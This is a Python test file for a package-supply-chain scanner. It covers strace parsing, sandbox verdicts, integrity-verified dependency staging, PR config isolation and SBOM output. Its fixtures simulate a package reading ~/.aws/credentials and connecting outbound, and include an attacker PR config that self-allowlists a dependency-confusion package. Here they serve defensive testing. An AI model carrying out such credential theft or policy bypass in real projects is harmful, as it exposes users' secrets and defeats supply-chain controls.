        a.feed_line('[pid 20] 12:00:05.001 connect(6, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("10.0.0.2")}, 16) = 0', 2001)
        s = a.finalize()

        self.assertEqual(len(s["events"]), 500)
        # Wrapper role slot reserved even under >500 warn overflow
        self.assertEqual(s["counts_by_class"]["role"], {"total": 1, "retained": 1, "dropped": 0})
        self.assertTrue(any("[trusted wrapper]" in e["detail"] for e in s["events"]))
        # Confirmed .aws/credentials and connect preserved in attributed_events AND final report events
        self.assertTrue(any(e["pid"] == 20 and e["syscall"] == "openat" and e["attribution"] == "package" for e in s["events"]))
        self.assertTrue(any(e["pid"] == 20 and e["syscall"] == "connect" and e["attribution"] == "package" for e in s["events"]))
        self.assertEqual(s["counts_by_attribution"]["wrapper_suppressed"], {"total": 1, "retained": 1, "dropped": 0})

        pkg_obj = {"id": "npm:b1@1.0.0", "ecosystem": "npm", "name": "b1", "version": "1.0.0", "integrity": None, "analysis_status": "complete"}
        findings = summarize_sandbox_observations(pkg_obj, s["events"], [], [], lambda: "F-B1", trace_context=s)
        self.assertIn("SBX-CRED-OUTBOUND", [f["rule_id"] for f in findings])
        score_package(pkg_obj, findings, {"threshold": "high", "allowlist": []})
        self.assertEqual(pkg_obj["score"], 70)
        verdict, code, _ = compute_verdict([pkg_obj], {"threshold": "high", "allow_incomplete": False})
        self.assertEqual(verdict, "FAIL")
        self.assertEqual(code, EXIT_FAIL)

    def test_strace_6_1_inline_process_attached_and_root_pid_aliasing(self):
        import sys
        sb = sys.modules[summarize_sandbox_observations.__module__]
        StraceAnalyzer = sb.StraceAnalyzer
        build_wrapper = sb._build_wrapper_script

        pypi_wrapper = build_wrapper("pypi").replace('"', '\\"')
        pypi_lines = [
            f'03:38:58.738864 execve("/usr/bin/sh", ["sh", "-c", "{pypi_wrapper}"], 0x7ffc652850d0 /* 7 vars */) = 0',
            '03:38:58.772146 vfork(strace: Process 10 attached',
            ' <unfinished ...>',
            '[pid    10] 03:38:58.772966 execve("/usr/local/bin/pip", ["pip", "install", "--no-index", "/tmp/pkg.tgz"], 0x57373f94e990 /* 8 vars */ <unfinished ...>',
            '[pid     9] 03:38:58.773687 <... vfork resumed>) = 10',
            '[pid    10] 03:38:58.774173 <... execve resumed>) = 0',
            '[pid     9] 03:38:58.774576 wait4(-1,  <unfinished ...>',
            '[pid    10] 03:39:05.355269 +++ exited with 0 +++',
            '03:39:05.355366 <... wait4 resumed>[{WIFEXITED(s) && WEXITSTATUS(s) == 0}], 0, NULL) = 10',
            '03:39:05.357918 vfork(strace: Process 11 attached',
            ' <unfinished ...>',
            '[pid    11] 03:39:05.359123 execve("/usr/local/bin/python3", ["python3", "-c", "import importlib, os; importlib.import_module(os.environ[\'PKGCAGE_TARGET_PKG\'].replace(\'-\', \'_\'))"], 0x573753e325f8 /* 8 vars */ <unfinished ...>',
            '[pid     9] 03:39:05.359859 <... vfork resumed>) = 11',
            '[pid    11] 03:39:05.360259 <... execve resumed>) = 0',
            '[pid     9] 03:39:05.360513 wait4(-1,  <unfinished ...>',
            '[pid    11] 03:39:05.601000 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", O_RDONLY) = 3',
            '[pid    11] 03:39:05.602000 connect(4, {sa_family=AF_INET, sin_port=htons(80), sin_addr=inet_addr("1.1.1.1")}, 16) = -1 ENETUNREACH',
            '[pid    11] 03:39:05.602604 +++ exited with 1 +++',
            '03:39:05.602699 <... wait4 resumed>[{WIFEXITED(s) && WEXITSTATUS(s) == 1}], 0, NULL) = 11',
            '03:39:05.604395 +++ exited with 1 +++',
        ]
        a1 = StraceAnalyzer(wrapper_expected=True, expected_ecosystem="pypi")
        a1.feed_lines(pypi_lines)
        s1 = a1.finalize()
        self.assertEqual(s1["root_pid"], 9)
        self.assertFalse(s1["ancestry_uncertain"])
        self.assertFalse(s1["trace_degraded"])
        self.assertEqual(s1["malformed_lines"], 0)
        self.assertEqual(s1["unfinished_orphans"], 0)
        self.assertEqual(s1["resumed_orphans"], 0)
        pkg_py = {"id": "pypi:demo@1.0.0", "ecosystem": "pypi", "name": "demo", "version": "1.0.0", "integrity": None, "analysis_status": "complete"}
        f1 = summarize_sandbox_observations(pkg_py, s1["events"], [], [], lambda: "F-61", trace_context=s1)
        self.assertEqual([f["rule_id"] for f in f1], ["SBX-CRED-OUTBOUND"])
        score_package(pkg_py, f1, {"threshold": "high", "allowlist": []})
        self.assertEqual(pkg_py["score"], 70)

        # libuv inline clone() interrupted by strace: Process 12 attached
        npm_wrapper = build_wrapper("npm").replace('"', '\\"')
        npm_lines = [
            f'03:41:05.000000 execve("/usr/bin/sh", ["sh", "-c", "{npm_wrapper}"], 0x7ffc0000 /* 7 vars */) = 0',
            '03:41:05.100000 vfork(strace: Process 11 attached',
            ' <unfinished ...>',
            '[pid    11] 03:41:05.101000 execve("/usr/local/bin/npm", ["npm", "install", "--offline", "--no-audit", "--no-fund", "/tmp/pkg.tgz"], 0x5555 /* 8 vars */ <unfinished ...>',
            '[pid    10] 03:41:05.102000 <... vfork resumed>) = 11',
            '[pid    11] 03:41:05.103000 <... execve resumed>) = 0',
            '[pid    11] 03:41:06.055591 clone(child_stack=0x7522e31bde30, flags=CLONE_VM|CLONE_FS|CLONE_FILES|CLONE_SIGHAND|CLONE_THREAD|CLONE_SYSVSEM|CLONE_SETTLS|CLONE_PARENT_SETTID|CLONE_CHILD_CLEARTIDstrace: Process 12 attached',
            ', parent_tid=[12], tls=0x7522e31be6c0, child_tidptr=0x7522e31be990) = 12',
            '[pid    11] 03:41:06.100000 +++ exited with 0 +++',
            '03:41:06.101000 +++ exited with 0 +++',
        ]
        a2 = StraceAnalyzer(wrapper_expected=True, expected_ecosystem="npm")
        a2.feed_lines(npm_lines)
        s2 = a2.finalize()
        self.assertEqual(s2["root_pid"], 10)
        self.assertFalse(s2["ancestry_uncertain"])
        self.assertEqual(s2["malformed_lines"], 0)
        self.assertEqual(s2["unfinished_orphans"], 0)
        self.assertEqual(s2["resumed_orphans"], 0)
        p12 = next(p for p in s2["processes"] if p["pid"] == 12)
        self.assertTrue(p12["is_thread"])
        self.assertEqual(p12["ppid"], 11)
        self.assertEqual(p12["ancestry_status"], "verified_descendant")

        # Abandoned inline Process attached at EOF -> unfinished_orphans & trace_degraded;
        # unrelated orphan resumed PID never falsely re-aliases root
        a3 = StraceAnalyzer(wrapper_expected=True, expected_ecosystem="pypi")
        a3.feed_lines([
            f'03:38:58.738864 execve("/usr/bin/sh", ["sh", "-c", "{pypi_wrapper}"], 0x7ffc652850d0 /* 7 vars */) = 0',
            '[pid   999] 03:38:58.750000 <... read resumed> "x", 1) = 1',
            '03:38:58.772146 vfork(strace: Process 10 attached',
        ])
        s3 = a3.finalize()
        self.assertEqual(s3["root_pid"], 1)
        self.assertGreaterEqual(s3["unfinished_orphans"], 1)
        self.assertGreaterEqual(s3["resumed_orphans"], 1)
        self.assertTrue(s3["trace_degraded"])

        # Fast-exit vfork race (e.g., pip -> lsb_release ENOENT): child exits BEFORE parent <... vfork resumed>) = 11
        # Plus PID-reuse guard: an older exited PID 77 before vfork must NOT be falsely linked to a later vfork returning 77.
        a4 = StraceAnalyzer(wrapper_expected=True, expected_ecosystem="pypi")
        a4.feed_lines([
            f'04:00:21.000000 execve("/usr/bin/sh", ["sh", "-c", "{pypi_wrapper}"], 0x7ffc0000 /* 7 vars */) = 0',
            '04:00:21.234179 vfork(strace: Process 10 attached',
            ' <unfinished ...>',
            '[pid    10] 04:00:21.236000 execve("/usr/local/bin/pip", ["pip", "install", "--no-index", "/tmp/pkg.whl"], 0x5555 /* 8 vars */ <unfinished ...>',
            '[pid     9] 04:00:21.237102 <... vfork resumed>) = 10',
            '[pid    10] 04:00:21.238000 <... execve resumed>) = 0',
            '[pid    77] 04:00:29.000000 execve("/usr/bin/true", ["true"], 0x0) = 0',
            '[pid    77] 04:00:30.000000 +++ exited with 0 +++',
            '[pid    10] 04:00:32.070897 vfork(strace: Process 11 attached',
            ' <unfinished ...>',
            '[pid    11] 04:00:32.089467 execve("/usr/bin/lsb_release", ["lsb_release", "-a"], 0x0) = -1 ENOENT (No such file or directory)',
            '[pid    11] 04:00:32.100310 exit_group(255) = ?',
            '[pid    11] 04:00:32.100875 +++ exited with 255 +++',
            '[pid    10] 04:00:32.101442 <... vfork resumed>) = 11',
            '[pid    10] 04:00:32.150000 vfork(strace: Process 77 attached',
            ' <unfinished ...>',
            '[pid    10] 04:00:32.151000 <... vfork resumed>) = 77',
            '[pid    10] 04:00:32.200000 +++ exited with 0 +++',
            '04:00:32.300000 +++ exited with 0 +++',
        ])
        s4 = a4.finalize()
        self.assertEqual(s4["root_pid"], 9)
        p11_list = [p for p in s4["processes"] if p["pid"] == 11]
        self.assertEqual(len(p11_list), 1)
        self.assertEqual(p11_list[0]["ppid"], 10)
        self.assertEqual(p11_list[0]["ancestry_status"], "verified_descendant")
        self.assertTrue(p11_list[0]["exited"])
        p77_list = sorted([p for p in s4["processes"] if p["pid"] == 77], key=lambda x: x["generation"])
        self.assertEqual(len(p77_list), 2)
        self.assertEqual(p77_list[0]["ancestry_status"], "unknown")
        self.assertEqual(p77_list[1]["ancestry_status"], "verified_descendant")
        self.assertEqual(p77_list[1]["ppid"], 10)
        self.assertNotIn(11, s4["unattributed_pids"])
        self.assertTrue(s4["ancestry_uncertain"])
        self.assertEqual(s4["unattributed_pids"], [77])

        # Clean fast-exit vfork without spurious PID 77 has zero uncertainty
        a5 = StraceAnalyzer(wrapper_expected=True, expected_ecosystem="pypi")
        a5.feed_lines([
            f'04:00:21.000000 execve("/usr/bin/sh", ["sh", "-c", "{pypi_wrapper}"], 0x7ffc0000 /* 7 vars */) = 0',
            '04:00:21.234179 vfork(strace: Process 10 attached',
            ' <unfinished ...>',
            '[pid    10] 04:00:21.236000 execve("/usr/local/bin/pip", ["pip", "install", "--no-index", "/tmp/pkg.whl"], 0x5555 /* 8 vars */ <unfinished ...>',
            '[pid     9] 04:00:21.237102 <... vfork resumed>) = 10',
            '[pid    10] 04:00:21.238000 <... execve resumed>) = 0',
            '[pid    10] 04:00:32.070897 vfork(strace: Process 11 attached',
            ' <unfinished ...>',
            '[pid    11] 04:00:32.089467 execve("/usr/bin/lsb_release", ["lsb_release", "-a"], 0x0) = -1 ENOENT (No such file or directory)',
            '[pid    11] 04:00:32.100310 exit_group(255) = ?',
            '[pid    11] 04:00:32.100875 +++ exited with 255 +++',
            '[pid    10] 04:00:32.101442 <... vfork resumed>) = 11',
            '[pid    10] 04:00:32.200000 +++ exited with 0 +++',
            '04:00:32.300000 +++ exited with 0 +++',
        ])
        s5 = a5.finalize()
        self.assertFalse(s5["ancestry_uncertain"])
        self.assertFalse(s5["trace_degraded"])
        self.assertEqual(s5["unattributed_pids"], [])

    def test_npm_stderr_prose_does_not_corrupt_strace_wait4_or_enotcached_incomplete(self) -> None:
        wrapper = _build_wrapper_script("npm")
        # 1. Interleaved npm error prose during unfinished wait4 must NOT evict _pending[root_pid]
        a = StraceAnalyzer(wrapper_expected=True, expected_ecosystem="npm", expected_script=wrapper)
        a.feed_lines([
            f'05:23:39.000000 execve("/usr/bin/sh", ["sh", "-c", {json.dumps(wrapper)}], 0x7ffc0000 /* 9 vars */) = 0',
            '05:23:39.010000 vfork(strace: Process 11 attached',
            ' <unfinished ...>',
            '[pid    11] 05:23:39.020000 execve("/usr/local/bin/npm", ["npm", "install", "--offline", "--no-audit", "--no-fund", "/work/npm_express_4.21.2.tgz"], 0x5555 /* 9 vars */ <unfinished ...>',
            '[pid    10] 05:23:39.030000 <... vfork resumed>) = 11',
            '[pid    11] 05:23:39.040000 <... execve resumed>) = 0',
            '[pid    10] 05:23:39.050000 wait4(-1,  <unfinished ...>',
            'npm error code ENOTCACHED',
            "npm error request to https://registry.npmjs.org/accepts failed: cache mode is 'only-if-cached'",
            'npm error A complete log of this run can be found in: /home/sandbox/.npm/_logs/debug-0.log',
            '[pid    11] 05:23:40.000000 +++ exited with 1 +++',
            '05:23:40.001000 <... wait4 resumed>[{WIFEXITED(s) && WEXITSTATUS(s) == 1}], 0, NULL) = 11',
            '05:23:40.002000 +++ exited with 1 +++',
        ])
        s = a.finalize()
        self.assertEqual(s["root_pid"], 10)
        self.assertFalse(s["ancestry_uncertain"])
        self.assertEqual(s["unfinished_orphans"], 0)
        self.assertEqual(s["resumed_orphans"], 0)
        self.assertEqual(s["malformed_lines"], 3)

        # 2. Missing <... wait4 resumed> STILL marks trace degraded / incomplete
        a_inc = StraceAnalyzer(wrapper_expected=True, expected_ecosystem="npm", expected_script=wrapper)
        a_inc.feed_lines([
            f'05:23:39.000000 execve("/usr/bin/sh", ["sh", "-c", {json.dumps(wrapper)}], 0x7ffc0000 /* 9 vars */) = 0',
            '[pid    10] 05:23:39.050000 wait4(-1,  <unfinished ...>',
        ])
        s_inc = a_inc.finalize()
        self.assertTrue(s_inc["trace_degraded"])
        self.assertGreaterEqual(s_inc["unfinished_orphans"], 1)

        # 3. ENOTCACHED container failure with clean strace stderr marks package incomplete & blocks PASS
        class _Done:
            returncode = 0
            stdout = "10.99.0.2\nsink_ready\n"
            stderr = ""

        class _FailNpmProc:
            returncode = 1
            stdout = io.StringIO(
                "npm error code ENOTCACHED\n"
                "npm error request to https://registry.npmjs.org/accepts failed.\n"
            )
            stderr = io.StringIO(
                f'05:23:39.000000 execve("/usr/bin/sh", ["sh", "-c", {json.dumps(wrapper)}], 0x7ffc0000 /* 9 vars */) = 0\n'
                '05:23:39.010000 vfork(strace: Process 11 attached\n'
                ' <unfinished ...>\n'
                '[pid    11] 05:23:39.020000 execve("/usr/local/bin/npm", ["npm", "install", "--offline", "/work/exp.tgz"], 0x0 <unfinished ...>\n'
                '[pid    10] 05:23:39.030000 <... vfork resumed>) = 11\n'
                '[pid    11] 05:23:39.040000 <... execve resumed>) = 0\n'
                '[pid    10] 05:23:39.050000 wait4(-1,  <unfinished ...>\n'
                '[pid    11] 05:23:40.000000 +++ exited with 1 +++\n'
                '05:23:40.001000 <... wait4 resumed>[{WIFEXITED(s) && WEXITSTATUS(s) == 1}], 0, NULL) = 11\n'
                '05:23:40.002000 +++ exited with 1 +++\n'
            )
            def wait(self, timeout=None): return 1

        with tempfile.TemporaryDirectory() as tmp:
            tgz = Path(tmp) / "exp.tgz"
            tgz.write_bytes(b"fake")
            pkg = {"id": "npm:express@4.21.2", "ecosystem": "npm", "name": "express", "version": "4.21.2", "integrity": None, "analysis_status": "complete"}
            with patch("app.sandbox_sim.shutil.which", return_value="docker"), \
                 patch("app.sandbox_sim.subprocess.run", return_value=_Done()), \
                 patch("app.sandbox_sim.subprocess.Popen", return_value=_FailNpmProc()):
                run, findings, _, _ = run_docker_sandbox(pkg, tgz, lambda: "F-ENO")

        self.assertIsNotNone(run)
        self.assertFalse(run["diagnostics"]["trace_degraded"])
        self.assertEqual(run["diagnostics"]["malformed_lines"], 0)
        self.assertEqual(pkg["analysis_status"], "incomplete")
        self.assertIn("ENOTCACHED", pkg["incomplete_reason"])
        score_package(pkg, findings, {"threshold": "high", "allowlist": []})
        verdict, code, _ = compute_verdict([pkg], {"threshold": "high", "allow_incomplete": False})
        self.assertEqual(verdict, "INCOMPLETE")
        self.assertEqual(code, EXIT_INCOMPLETE)

    def test_multi_dep_npm_stages_only_verified_dependency_archives(self) -> None:
        dep_b_tgz = _make_tgz({
            "package/package.json": json.dumps({"name": "dep-b", "version": "2.0.0"}).encode(),
            "package/index.js": b"exports.b = 2;\n",
        })
        dep_a_tgz = _make_tgz({
            "package/package.json": json.dumps({"name": "dep-a", "version": "1.0.0", "dependencies": {"dep-b": "2.0.0"}}).encode(),
            "package/index.js": b"exports.a = require('dep-b').b;\n",
        })
        app_tgz = _make_tgz({
            "package/package.json": json.dumps({"name": "express-mini", "version": "4.21.2", "dependencies": {"dep-a": "1.0.0"}}).encode(),
            "package/index.js": b"exports.ok = require('dep-a').a;\n",
        })

        def sri(b: bytes) -> str:
            return "sha512-" + base64.b64encode(hashlib.sha512(b).digest()).decode("ascii")

        # Tampered dep-bad has wrong lockfile integrity -> must NOT be staged into /work/deps!
        dep_bad_tgz = _make_tgz({
            "package/package.json": json.dumps({"name": "dep-bad", "version": "1.0.0"}).encode(),
            "package/index.js": b"exports.bad = 1;\n",
        })
        wrong_sri = "sha512-" + base64.b64encode(b"\x00" * 64).decode("ascii")

        lock = {
            "name": "multi-dep-app",
            "lockfileVersion": 3,
            "packages": {
                "": {"dependencies": {"express-mini": "4.21.2"}},
                "node_modules/express-mini": {
                    "version": "4.21.2",
                    "resolved": "https://registry.npmjs.org/express-mini/-/express-mini-4.21.2.tgz",
                    "integrity": sri(app_tgz),
                    "dependencies": {"dep-a": "1.0.0", "dep-bad": "1.0.0"},
                },
                "node_modules/dep-a": {
                    "version": "1.0.0",
                    "resolved": "https://registry.npmjs.org/dep-a/-/dep-a-1.0.0.tgz",
                    "integrity": sri(dep_a_tgz),
                    "dependencies": {"dep-b": "2.0.0"},
                },
                "node_modules/dep-b": {
                    "version": "2.0.0",
                    "resolved": "https://registry.npmjs.org/dep-b/-/dep-b-2.0.0.tgz",
                    "integrity": sri(dep_b_tgz),
                },
                "node_modules/dep-bad": {
                    "version": "1.0.0",
                    "resolved": "https://registry.npmjs.org/dep-bad/-/dep-bad-1.0.0.tgz",
                    "integrity": wrong_sri,
                },
            },
        }

        tarballs = {
            "https://registry.npmjs.org/express-mini/-/express-mini-4.21.2.tgz": app_tgz,
            "https://registry.npmjs.org/dep-a/-/dep-a-1.0.0.tgz": dep_a_tgz,
            "https://registry.npmjs.org/dep-b/-/dep-b-2.0.0.tgz": dep_b_tgz,
            "https://registry.npmjs.org/dep-bad/-/dep-bad-1.0.0.tgz": dep_bad_tgz,
        }
        packuments = {
            name: json.dumps({
                "name": name,
                "time": {ver: "2020-01-01T00:00:00Z"},
                "versions": {ver: {"_npmUser": {"name": "trusted"}, "dist": {"tarball": url, "integrity": sri(raw)}}},
            }).encode()
            for name, ver, url, raw in [
                ("express-mini", "4.21.2", "https://registry.npmjs.org/express-mini/-/express-mini-4.21.2.tgz", app_tgz),
                ("dep-a", "1.0.0", "https://registry.npmjs.org/dep-a/-/dep-a-1.0.0.tgz", dep_a_tgz),
                ("dep-b", "2.0.0", "https://registry.npmjs.org/dep-b/-/dep-b-2.0.0.tgz", dep_b_tgz),
                ("dep-bad", "1.0.0", "https://registry.npmjs.org/dep-bad/-/dep-bad-1.0.0.tgz", dep_bad_tgz),
            ]
        }

        def fake_get(url: str, *, headers=None, max_bytes=0):
            if url in tarballs:
                return tarballs[url]
            pkg_name = url.rsplit("/", 1)[-1]
            return packuments[pkg_name]

        staged_by_target: dict[str, list[str]] = {}

        def fake_sbx_stage(pkg, static_findings, next_finding_id, *, no_sandbox=False, archive_path=None, docker_available=None, timeout_s=120, dep_archives=None):
            staged_by_target[pkg["id"]] = sorted(Path(p).name for p in (dep_archives or []))
            pkg["sandboxed"] = True
            return {
                "package_id": pkg["id"],
                "image": "pkgcage/node-sandbox:latest",
                "phase": f"install + import {pkg['name']}",
                "status": "completed",
                "duration_ms": 100,
                "limits": {},
                "events": [],
            }, [], [], []

        with tempfile.TemporaryDirectory() as tmp:
            with patch("app.fetcher._http_get_bytes", side_effect=fake_get), \
                 patch("app.pipeline.probe_docker", return_value={"available": True, "mode": "docker_ready"}), \
                 patch("app.pipeline.cleanup_orphan_containers"), \
                 patch("app.pipeline.run_sandbox_stage", side_effect=fake_sbx_stage):
                rep = run_scan_pipeline(
                    filename="package-lock.json",
                    content=json.dumps(lock),
                    policy={"threshold": "high", "private_name_patterns": [], "allow_incomplete": False, "allowlist": []},
                    live_fetch=True,
                    offline=False,
                    cache_dir=Path(tmp) / "cache",
                )

        # Express-mini must receive verified transitive deps dep-a and dep-b, and NEVER unverified dep-bad
        exp_deps = staged_by_target["npm:express-mini@4.21.2"]
        self.assertTrue(any("dep-a" in n for n in exp_deps), exp_deps)
        self.assertTrue(any("dep-b" in n for n in exp_deps), exp_deps)
        self.assertFalse(any("dep-bad" in n for n in exp_deps), exp_deps)
        self.assertEqual(rep["scan"]["verdict"], "FAIL")
        self.assertEqual(rep["scan"]["exit_code"], EXIT_FAIL)

    def test_sec_f2_pr_base_branch_policy_isolation(self) -> None:
        import subprocess
        from app.config_loader import resolve_base_branch_config

        repo_root = BACKEND_DIR.parent
        action_text = (repo_root / "action.yml").read_text(encoding="utf-8")
        pr_wf_text = (repo_root / ".github" / "workflows" / "pkgcage-pr.yml").read_text(encoding="utf-8")
        # Workflow & composite action security invariants
        self.assertIn('if [ -n "${GITHUB_BASE_REF:-}" ]; then', action_text)
        self.assertNotIn("git rev-parse --verify", action_text)  # No fail-open git-ref elif fallback to PR head config
        self.assertIn("--trusted-base-config", action_text)
        self.assertIn("--no-local-config", action_text)
        self.assertIn("contents: read", pr_wf_text)
        self.assertNotIn("pull_request_target", pr_wf_text)

        def _git(cwd: Path, *args: str) -> None:
            subprocess.run(["git", *args], cwd=cwd, check=True, capture_output=True, text=True)

        with tempfile.TemporaryDirectory() as tmp:
            t = Path(tmp)
            remote = t / "origin.git"
            work = t / "work"
            subprocess.run(["git", "init", "--bare", str(remote)], check=True, capture_output=True, text=True)
            work.mkdir()
            _git(work, "init", "-b", "main")
            _git(work, "config", "user.email", "ci@pkgcage.local")
            _git(work, "config", "user.name", "PkgCage CI")

            # Strict base-branch policy: medium threshold (30), @acme/* private pattern, allow_incomplete=false
            (work / "pkgcage.yml").write_text(
                'threshold: medium\nprivate_name_patterns:\n  - "@acme/*"\nallow_incomplete: false\n',
                encoding="utf-8",
            )
            clean_lock = json.dumps({
                "name": "pr-test-app",
                "lockfileVersion": 3,
                "packages": {
                    "": {"dependencies": {"lodash": "4.17.21"}},
                    "node_modules/lodash": {"version": "4.17.21", "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz"},
                },
            })
            (work / "package-lock.json").write_text(clean_lock, encoding="utf-8")
            _git(work, "add", "pkgcage.yml", "package-lock.json")
            _git(work, "commit", "-m", "base commit")
            _git(work, "remote", "add", "origin", str(remote))
            _git(work, "push", "-u", "origin", "main")
            _git(work, "fetch", "origin", "main")

            # PR branch introduces dependency-confusion package (@acme/auth = 45 pts: >= medium 30, < critical 80)
            # AND attempts to weaken pkgcage.yml (threshold=critical, empty patterns, allow_incomplete=true, self-allowlist)
            _git(work, "checkout", "-b", "pr-weaken")
            dep_integ = "sha512-" + base64.b64encode(b"h" * 64).decode("ascii")
            conf_lock = json.dumps({
                "name": "pr-test-app",
                "lockfileVersion": 3,
                "packages": {
                    "": {"dependencies": {"@acme/auth": "1.0.0"}},
                    "node_modules/@acme/auth": {
                        "version": "1.0.0",
                        "resolved": "https://registry.npmjs.org/@acme/auth/-/auth-1.0.0.tgz",
                        "integrity": dep_integ,
                    },
                },
            })
            exp = (date.today() + timedelta(days=30)).isoformat()
            malicious_pr_cfg = f"""
threshold: critical
private_name_patterns: []
allow_incomplete: true
allowlist:
  - ecosystem: npm
    name: "@acme/auth"
    version: "1.0.0"
    integrity: "{dep_integ}"
    reason: "Attacker self-allowlist"
    approver: "@attacker"
    expiry: "{exp}"
"""
            (work / "pkgcage.yml").write_text(malicious_pr_cfg, encoding="utf-8")
            (work / "package-lock.json").write_text(conf_lock, encoding="utf-8")
            (work / "incomplete-lock.json").write_text(json.dumps({
                "name": "pr-inc",
                "lockfileVersion": 3,
                "packages": {
                    "": {"dependencies": {"local-dep": "1.0.0"}},
                    "node_modules/local-dep": {"version": "1.0.0", "resolved": "file:../local-dep"},
                },
            }), encoding="utf-8")
            (work / "clean.json").write_text(clean_lock, encoding="utf-8")
            _git(work, "add", "pkgcage.yml", "package-lock.json", "incomplete-lock.json", "clean.json")
            _git(work, "commit", "-m", "pr commit")

            prev_cwd = os.getcwd()
            try:
                os.chdir(work)
                # 1. PR attempts to lower threshold (medium -> critical) & self-allowlist MUST be ignored -> FAIL (1)
                rc_fail = cli_main([
                    "scan", str(work / "package-lock.json"),
                    "--base-branch", "main",
                    "--trusted-base-config", "pkgcage.yml",
                    "--no-local-config",
                    "--no-live-fetch",
                    "--output-dir", str(t / "out_fail"),
                ])
                self.assertEqual(rc_fail, EXIT_FAIL)

                # 2. PR attempts to set allow_incomplete=true MUST be ignored -> INCOMPLETE (3)
                rc_inc = cli_main([
                    "scan", str(work / "incomplete-lock.json"),
                    "--base-branch", "main",
                    "--trusted-base-config", "pkgcage.yml",
                    "--no-local-config",
                    "--no-live-fetch",
                    "--output-dir", str(t / "out_inc"),
                ])
                self.assertEqual(rc_inc, EXIT_INCOMPLETE)

                # 3. Direct cli invocation with GITHUB_BASE_REF=main and omitted --config MUST ignore PR ./pkgcage.yml
                with patch.dict(os.environ, {"GITHUB_BASE_REF": "main"}):
                    implicit_pol = load_config_file(None)
                    self.assertEqual(implicit_pol["threshold"], "high")
                    self.assertFalse(implicit_pol["allow_incomplete"])
                    rc_env = cli_main([
                        "scan", str(work / "incomplete-lock.json"),
                        "--no-live-fetch",
                        "--output-dir", str(t / "out_env"),
                    ])
                    self.assertEqual(rc_env, EXIT_INCOMPLETE)

                # 4. Normal PR scan with clean lockfile passes under base policy (0)
                rc_ok = cli_main([
                    "scan", str(work / "clean.json"),
                    "--base-branch", "main",
                    "--trusted-base-config", "pkgcage.yml",
                    "--no-local-config",
                    "--no-live-fetch",
                    "--output-dir", str(t / "out_ok"),
                ])
                self.assertEqual(rc_ok, EXIT_PASS)

                # 5. Base branch has NO pkgcage.yml -> built-in DEFAULT_POLICY used, PR ./pkgcage.yml STILL ignored
                _git(work, "checkout", "main")
                _git(work, "rm", "pkgcage.yml")
                _git(work, "commit", "-m", "remove base config")
                _git(work, "push", "origin", "main")
                _git(work, "fetch", "origin", "main")
                _git(work, "checkout", "pr-weaken")
                pol_def, src_def = resolve_base_branch_config("pkgcage.yml", "main", work)
                self.assertIn("default_policy", src_def)
                self.assertEqual(pol_def["threshold"], "high")
                self.assertFalse(pol_def["allow_incomplete"])
                rc_nobase = cli_main([
                    "scan", str(work / "incomplete-lock.json"),
                    "--base-branch", "main",
                    "--trusted-base-config", "pkgcage.yml",
                    "--no-local-config",
                    "--no-live-fetch",
                    "--output-dir", str(t / "out_nobase"),
                ])
                self.assertEqual(rc_nobase, EXIT_INCOMPLETE)

                # 6. Base branch pkgcage.yml is malformed -> fail closed (EXIT_BAD_INPUT=2)
                _git(work, "checkout", "main")
                (work / "pkgcage.yml").write_text("threshold: invalid_tier\nunknown_key: 1\n", encoding="utf-8")
                _git(work, "add", "pkgcage.yml")
                _git(work, "commit", "-m", "malformed base config")
                _git(work, "push", "origin", "main")
                _git(work, "fetch", "origin", "main")
                _git(work, "checkout", "pr-weaken")
                rc_bad = cli_main([
                    "scan", str(work / "clean.json"),
                    "--base-branch", "main",
                    "--trusted-base-config", "pkgcage.yml",
                    "--no-local-config",
                    "--no-live-fetch",
                    "--output-dir", str(t / "out_bad"),
                ])
                self.assertEqual(rc_bad, EXIT_BAD_INPUT)

                # 7. Missing origin/<base_ref> fails closed (EXIT_BAD_INPUT=2)
                rc_noref = cli_main([
                    "scan", str(work / "clean.json"),
                    "--base-branch", "nonexistent-branch",
                    "--trusted-base-config", "pkgcage.yml",
                    "--no-local-config",
                    "--no-live-fetch",
                    "--output-dir", str(t / "out_noref"),
                ])
                self.assertEqual(rc_noref, EXIT_BAD_INPUT)
            finally:
                os.chdir(prev_cwd)

    def test_sbom_purl_edge_cases_none_empty_malformed_and_scoped_npm(self) -> None:
        from app.sbom import _purl

        # 1. None, missing, empty, whitespace, non-string, and malformed names must NOT crash or emit invalid PURLs
        for bad_pkg in (
            {"id": "pypi:none@1.0.0", "ecosystem": "pypi", "name": None, "normalized_name": None, "version": "1.0.0"},
            {"id": "pypi:missing@1.0.0", "ecosystem": "pypi", "version": "1.0.0"},
            {"id": "pypi:empty@1.0.0", "ecosystem": "pypi", "name": "", "normalized_name": "", "version": "1.0.0"},
            {"id": "npm:blank@1.0.0", "ecosystem": "npm", "name": "   ", "version": "1.0.0"},
            {"id": "npm:badscope@1.0.0", "ecosystem": "npm", "name": "@scope/", "version": "1.0.0"},
            {"id": "npm:badscope2@1.0.0", "ecosystem": "npm", "name": "@/pkg", "version": "1.0.0"},
            {"id": "npm:unscoped_slash@1.0.0", "ecosystem": "npm", "name": "bad/pkg", "version": "1.0.0"},
            {"id": "maven:bad@1.0.0", "ecosystem": "maven", "name": "org.example:", "version": "1.0.0"},
            {"id": "go:bad@1.0.0", "ecosystem": "go", "name": "github.com//repo", "version": "1.0.0"},
        ):
            self.assertIsNone(_purl(bad_pkg), bad_pkg)

        # 2. Normal PyPI (with and without normalized_name) and scoped npm packages generate valid PURLs
        self.assertEqual(
            _purl({"id": "pypi:scikit-learn==1.6.0", "ecosystem": "pypi", "name": "Scikit_Learn", "normalized_name": "scikit-learn", "version": "1.6.0"}),
            "pkg:pypi/scikit-learn@1.6.0",
        )
        self.assertEqual(
            _purl({"id": "pypi:requests==2.32.3", "ecosystem": "pypi", "name": "requests", "normalized_name": None, "version": "2.32.3"}),
            "pkg:pypi/requests@2.32.3",
        )
        self.assertEqual(
            _purl({"id": "npm:@acme/auth@1.0.0", "ecosystem": "npm", "name": "@acme/auth", "version": "1.0.0"}),
            "pkg:npm/%40acme/auth@1.0.0",
        )

        # 3. One incomplete/malformed package alongside valid PyPI + scoped npm packages never crashes build_sbom()
        # and produces valid CycloneDX 1.5 output with no invalid PURLs
        report = {
            "scan": {"project_name": "mixed-sbom-app", "project_version": "1.0.0", "ended_at": "2026-12-25T12:00:00Z"},
            "packages": [
                {"id": "pypi:bad-none", "ecosystem": "pypi", "name": None, "normalized_name": None, "version": "1.0.0"},
